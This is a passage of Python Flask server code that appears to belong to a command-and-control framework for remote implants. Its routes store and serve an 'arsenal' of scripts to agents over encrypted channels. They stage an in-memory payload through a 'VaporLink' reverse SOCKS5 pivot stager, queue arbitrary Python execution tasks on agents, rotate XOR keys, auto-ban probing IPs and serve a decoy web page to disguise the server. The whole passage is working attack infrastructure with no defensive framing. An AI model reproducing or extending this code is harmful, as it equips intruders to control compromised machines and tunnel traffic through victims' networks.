    @app.route('/api/deactivate_default_subnets', methods=['POST'])
    @login_required
    def deactivate_default_subnets():
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            c.execute("UPDATE ip_whitelist SET enabled=0 WHERE ip_range IN (?, ?) AND description LIKE 'Default allow all%'",
                      ("0.0.0.0/0", "::/0"))
            conn.commit()
            conn.close()
            return jsonify({'status': 'success', 'message': 'Default subnets deactivated'})
        except Exception as e:
            app.logger.error(f"Error deactivating default subnets: {str(e)}")
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/reactivate_default_subnets', methods=['POST'])
    @login_required
    def reactivate_default_subnets():
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            c.execute("UPDATE ip_whitelist SET enabled=1 WHERE ip_range IN (?, ?) AND description LIKE 'Default allow all%'",
                      ("0.0.0.0/0", "::/0"))
            conn.commit()
            conn.close()
            return jsonify({'status': 'success', 'message': 'Default subnets reactivated'})
        except Exception as e:
            app.logger.error(f"Error reactivating default subnets: {str(e)}")
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/settings', methods=['GET', 'POST'])
    @login_required
    def manage_settings():
        try:
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            if request.method == 'POST':
                data = request.get_json() or {}
                for k, v in data.items():
                    c.execute("INSERT OR REPLACE INTO settings (key, value) VALUES (?, ?)", (k, str(v)))
                conn.commit()
                conn.close()
                return jsonify({'status': 'success', 'message': 'Settings updated'})
            else:
                c.execute("SELECT key, value FROM settings")
                settings = {row[0]: row[1] for row in c.fetchall()}
                conn.close()
                return jsonify({'status': 'success', 'settings': settings})
        except Exception as e:
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/arsenal/upload', methods=['POST'])
    @login_required
    def upload_arsenal():
        if 'file' not in request.files:
            return jsonify({'status': 'error', 'message': 'No file provided'}), 400

        file = request.files['file']
        if not file.filename:
            return jsonify({'status': 'error', 'message': 'No file selected'}), 400

        safe_name = secure_filename(file.filename)
        if not safe_name:
            return jsonify({'status': 'error', 'message': 'Invalid filename'}), 400

        arsenal_dir = os.path.join(CONFIG.upload_folder, 'arsenal')
        os.makedirs(arsenal_dir, exist_ok=True)
        file.save(os.path.join(arsenal_dir, safe_name))
        return jsonify({'status': 'success'})

    @app.route('/api/arsenal/delete/<string:filename>', methods=['DELETE'])
    @login_required
    def delete_arsenal(filename):
        safe_name = secure_filename(filename)
        arsenal_dir = os.path.join(CONFIG.upload_folder, 'arsenal')
        file_path = os.path.join(arsenal_dir, safe_name)
        if safe_name and os.path.isfile(file_path):
            os.remove(file_path)
            return jsonify({'status': 'success'})
        return jsonify({'status': 'error', 'message': 'File not found'}), 404

    @app.route('/api/arsenal/download/<string:filename>')
    @login_required
    def download_arsenal_file(filename):
        safe_name = secure_filename(filename)
        arsenal_dir = os.path.join(CONFIG.upload_folder, 'arsenal')
        return send_from_directory(arsenal_dir, safe_name, as_attachment=True)

    @app.route('/api/arsenal/list', methods=['GET'])
    @login_required
    def list_arsenal():
        arsenal_dir = os.path.join(CONFIG.upload_folder, 'arsenal')
        os.makedirs(arsenal_dir, exist_ok=True)
        files = [f for f in os.listdir(arsenal_dir) if os.path.isfile(os.path.join(arsenal_dir, f))]
        return jsonify({'status': 'success', 'files': files})

    @app.route('/api/arsenal/read/<string:filename>', methods=['GET'])
    @login_required
    def read_arsenal_script(filename):
        safe_name = secure_filename(filename)
        if not safe_name:
            return jsonify({'status': 'error', 'message': 'Invalid filename'}), 400
        arsenal_dir = os.path.realpath(os.path.join(CONFIG.upload_folder, 'arsenal'))
        file_path = os.path.realpath(os.path.join(arsenal_dir, safe_name))
        if not file_path.startswith(arsenal_dir + os.sep) or not os.path.isfile(file_path):
            return jsonify({'status': 'error', 'message': 'File not found in Arsenal'}), 404
        try:
            with open(file_path, 'r', encoding='utf-8', errors='replace') as f:
                content = f.read(2 * 1024 * 1024)  # Cap at 2MB for script preview/execution
            return jsonify({'status': 'success', 'filename': safe_name, 'content': content})
        except Exception as e:
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/arsenal/agent_fetch', methods=['POST'])
    def agent_fetch_arsenal_file():
        """Encrypted endpoint allowing running agent scripts to fetch files on-demand from Operator Arsenal."""
        try:
            if not request.data:
                return Response(SecureComms.encrypt({'status': 'error', 'message': 'No encrypted payload provided'}), status=400, mimetype='application/octet-stream')
            req_data = SecureComms.decrypt(request.data)
            if not isinstance(req_data, dict):
                return Response(SecureComms.encrypt({'status': 'error', 'message': 'Invalid request format'}), status=400, mimetype='application/octet-stream')

            raw_filename = (req_data.get('filename') or '').strip()
            safe_name = secure_filename(raw_filename)
            if not safe_name:
                return Response(SecureComms.encrypt({'status': 'error', 'message': 'Invalid filename'}), status=400, mimetype='application/octet-stream')

            arsenal_dir = os.path.realpath(os.path.join(CONFIG.upload_folder, 'arsenal'))
            file_path = os.path.realpath(os.path.join(arsenal_dir, safe_name))
            if not file_path.startswith(arsenal_dir + os.sep) or not os.path.isfile(file_path):
                return Response(SecureComms.encrypt({'status': 'error', 'message': f"File '{safe_name}' not found in Arsenal"}), status=404, mimetype='application/octet-stream')

            with open(file_path, 'rb') as f:
                encoded_bytes = base64.b64encode(f.read()).decode('ascii')

            return Response(
                SecureComms.encrypt({
                    'status': 'success',
                    'filename': safe_name,
                    'data': encoded_bytes
                }),
                status=200,
                mimetype='application/octet-stream'
            )
        except Exception as e:
            app.logger.error(f"Arsenal agent_fetch error: {str(e)}")
            return Response(SecureComms.encrypt({'status': 'error', 'message': 'Fetch failed'}), status=500, mimetype='application/octet-stream')

    # ================================================================
    # VaporLink Stealth SOCKS5 Pivot API Endpoints
    # ================================================================
    from glycon.vaporlink import VAPORLINK_MANAGER
    import hmac

    @app.route('/api/vaporlink/stage', methods=['GET'])
    def vaporlink_http_stage():
        client_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
        if client_ip and ',' in client_ip:
            client_ip = client_ip.split(',')[0].strip()

        if VAPORLINK_MANAGER.is_ip_banned(client_ip):
            return abort(403)

        client_token = request.headers.get('X-Vapor-Token', '')
        auth_token = VAPORLINK_MANAGER.config.get('conn_token', '')
        if not client_token or not auth_token or not hmac.compare_digest(client_token, auth_token):
            VAPORLINK_MANAGER.failed_attempts[client_ip] = VAPORLINK_MANAGER.failed_attempts.get(client_ip, 0) + 1
            if VAPORLINK_MANAGER.failed_attempts[client_ip] >= 3:
                VAPORLINK_MANAGER.ban_ip(client_ip, "Auto-ban: 3 failed stager token attempts")
            return abort(404)

        VAPORLINK_MANAGER.failed_attempts[client_ip] = 0
        insecure = request.headers.get('X-Vapor-SSL', '0') == '0'
        body = VAPORLINK_MANAGER.build_agent_script(insecure=insecure)
        VAPORLINK_MANAGER.log("STAGER", f"Delivered in-memory payload via C2 /api/vaporlink/stage to {client_ip}")
        return app.response_class(body, mimetype='text/plain', headers={'Cache-Control': 'no-store'})

    @app.route('/api/vaporlink/status', methods=['GET'])
    @login_required
    def vaporlink_status():
        insecure = request.args.get('insecure', '1') != '0'
        return jsonify({
            'status': 'success',
            'data': VAPORLINK_MANAGER.get_status(insecure_preview=insecure)
        })

    @app.route('/api/vaporlink/config', methods=['POST'])
    @login_required
    def vaporlink_update_config():
        try:
            data = request.get_json() or {}
            updates = {}

            if 'ws_link' in data and data['ws_link']:
                clean_link = str(data['ws_link']).strip()
                for prefix in ('https://', 'http://', 'wss://', 'ws://'):
                    if clean_link.startswith(prefix):
                        clean_link = clean_link[len(prefix):]
                updates['ws_link'] = clean_link

            if 'ws_link_custom' in data:
                updates['ws_link_custom'] = 'on' if bool(data['ws_link_custom']) else 'off'

            if 'public_tls' in data:
                updates['public_tls'] = 'on' if bool(data['public_tls']) else 'off'

            if 'ws_ip' in data and data['ws_ip']:
                updates['ws_ip'] = str(data['ws_ip']).strip()

            if 'ws_port' in data:
                ws_port = int(data['ws_port'])
                if not (1 <= ws_port <= 65535):
                    return jsonify({'status': 'error', 'message': 'Invalid WS port (1-65535)'}), 400
                updates['ws_port'] = str(ws_port)

            if 'socks_ip' in data and data['socks_ip']:
                updates['socks_ip'] = str(data['socks_ip']).strip()

            if 'socks_port' in data:
                socks_port = int(data['socks_port'])
                if not (1 <= socks_port <= 65535):
                    return jsonify({'status': 'error', 'message': 'Invalid SOCKS5 port (1-65535)'}), 400
                updates['socks_port'] = str(socks_port)

            if 'web_server' in data:
                updates['web_server'] = 'on' if bool(data['web_server']) else 'off'

            if 'tls_enabled' in data:
                updates['tls_enabled'] = 'on' if bool(data['tls_enabled']) else 'off'

            if 'mode' in data:
                if data['mode'] == 'standalone-https':
                    updates['tls_enabled'] = 'on'
                    updates['ws_ip'] = data.get('ws_ip', '0.0.0.0')
                elif data['mode'] == 'proxy-mode':
                    updates['tls_enabled'] = 'off'
                    updates['ws_ip'] = data.get('ws_ip', '127.0.0.1')

            VAPORLINK_MANAGER.save_config(updates)
            VAPORLINK_MANAGER.restart_listeners()
            return jsonify({
                'status': 'success',
                'message': 'VaporLink configuration updated and listeners reloaded',
                'data': VAPORLINK_MANAGER.get_status(insecure_preview=True)
            })
        except Exception as e:
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/vaporlink/genkey', methods=['POST'])
    @login_required
    def vaporlink_genkey():
        try:
            VAPORLINK_MANAGER.rotate_keys()
            return jsonify({
                'status': 'success',
                'message': 'Rotated 16-byte XOR key and 32-byte Connection Token',
                'data': VAPORLINK_MANAGER.get_status(insecure_preview=True)
            })
        except Exception as e:
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/vaporlink/session/primary', methods=['POST'])
    @login_required
    def vaporlink_set_primary():
        data = request.get_json() or {}
        session_id = data.get('session_id', '').strip()
        if not session_id:
            return jsonify({'status': 'error', 'message': 'session_id is required'}), 400
        if VAPORLINK_MANAGER.set_primary_session(session_id):
            return jsonify({
                'status': 'success',
                'message': f'Primary SOCKS5 proxy routed to session {session_id}',
                'data': VAPORLINK_MANAGER.get_status(insecure_preview=True)
            })
        return jsonify({'status': 'error', 'message': 'Session not found'}), 404

    @app.route('/api/vaporlink/session/kick', methods=['POST'])
    @login_required
    def vaporlink_kick_session():
        data = request.get_json() or {}
        session_id = data.get('session_id', '').strip()
        if not session_id:
            return jsonify({'status': 'error', 'message': 'session_id is required'}), 400
        if VAPORLINK_MANAGER.kick_session(session_id):
            return jsonify({
                'status': 'success',
                'message': f'Terminated session {session_id}',
                'data': VAPORLINK_MANAGER.get_status(insecure_preview=True)
            })
        return jsonify({'status': 'error', 'message': 'Session not found'}), 404

    @app.route('/api/vaporlink/agent/<string:agent_id>/control', methods=['POST'])
    @login_required
    def vaporlink_agent_control(agent_id):
        try:
            data = request.get_json() or {}
            action = data.get('action', 'start').lower()
            if action not in ('start', 'stop'):
                return jsonify({'status': 'error', 'message': 'Invalid action (use start or stop)'}), 400

            if action == 'stop':
                # Also immediately disconnect any active server-side session for this agent
                for sid, sess in list(VAPORLINK_MANAGER.sessions.items()):
                    if sess.agent_id == agent_id:
                        VAPORLINK_MANAGER.kick_session(sid)

            python_code = VAPORLINK_MANAGER.build_agent_memory_task(action=action, agent_id=agent_id)
            conn = sqlite3.connect(CONFIG.database)
            c = conn.cursor()
            c.execute("SELECT hostname FROM agents WHERE id = ?", (agent_id,))
            row = c.fetchone()
            if not row:
                conn.close()
                return jsonify({'status': 'error', 'message': 'Agent not found'}), 404
            hostname = row[0]

            c.execute(
                '''INSERT INTO tasks (agent_id, task_type, task_data, status, created_at)
                   VALUES (?, ?, ?, 'pending', ?)''',
                (agent_id, 'execute_python', json.dumps({'code': python_code}), datetime.now().isoformat())
            )
            task_id = c.lastrowid
            conn.commit()
            conn.close()

            VAPORLINK_MANAGER.log(
                "INFO",
                f"Queued VaporLink reverse SOCKS5 {action.upper()} task (#{task_id}) for agent {hostname} ({agent_id})"
            )
            return jsonify({
                'status': 'success',
                'task_id': task_id,
                'message': f'Queued VaporLink SOCKS5 {action} task for {hostname}'
            })
        except Exception as e:
            return jsonify({'status': 'error', 'message': str(e)}), 500

    @app.route('/api/vaporlink/ban', methods=['POST'])
    @login_required
    def vaporlink_ban_ip():
        data = request.get_json() or {}
        ip = str(data.get('ip', '')).strip()
        reason = str(data.get('reason', 'Manual operator ban')).strip()
        if not ip:
            return jsonify({'status': 'error', 'message': 'IP address is required'}), 400
        try:
            ipaddress.ip_address(ip)
        except ValueError:
            return jsonify({'status': 'error', 'message': 'Invalid IP address format'}), 400

        VAPORLINK_MANAGER.ban_ip(ip, reason)
        return jsonify({
            'status': 'success',
            'message': f'Banned IP {ip}',
            'banned_ips': VAPORLINK_MANAGER.get_banned_ips()
        })

    @app.route('/api/vaporlink/ban/<path:ip>', methods=['DELETE'])
    @login_required
    def vaporlink_unban_ip(ip):
        VAPORLINK_MANAGER.unban_ip(ip)
        return jsonify({
            'status': 'success',
            'message': f'Allowed IP {ip}',
            'banned_ips': VAPORLINK_MANAGER.get_banned_ips()
        })

    @app.route('/api/vaporlink/logs/clear', methods=['POST'])
    @login_required
    def vaporlink_clear_logs():
        VAPORLINK_MANAGER.logs.clear()
        VAPORLINK_MANAGER.log("INFO", "Log console cleared by operator.")
        return jsonify({'status': 'success'})

    @app.route('/vaporlink/decoy', methods=['GET'])
    def vaporlink_decoy_page():
        if not VAPORLINK_MANAGER.config.get('web_server', True):
            return abort(404)
        html = VAPORLINK_MANAGER.get_decoy_html()
        return app.response_class(html, mimetype='text/html')

    @app.route('/api/vaporlink/decoy', methods=['GET', 'POST'])
    @login_required
    def vaporlink_decoy_config():
        if request.method == 'GET':
            return jsonify({
                'status': 'success',
                'html': VAPORLINK_MANAGER.get_decoy_html()
            })
        data = request.get_json() or {}
        reset_default = bool(data.get('reset', False))
        html_content = str(data.get('html', ''))
        updated = VAPORLINK_MANAGER.save_decoy_html(html_content, reset_default=reset_default)
        return jsonify({
            'status': 'success',
            'message': 'Decoy webpage reset to default' if reset_default else 'Decoy webpage saved',
            'html': updated
        })

    return app
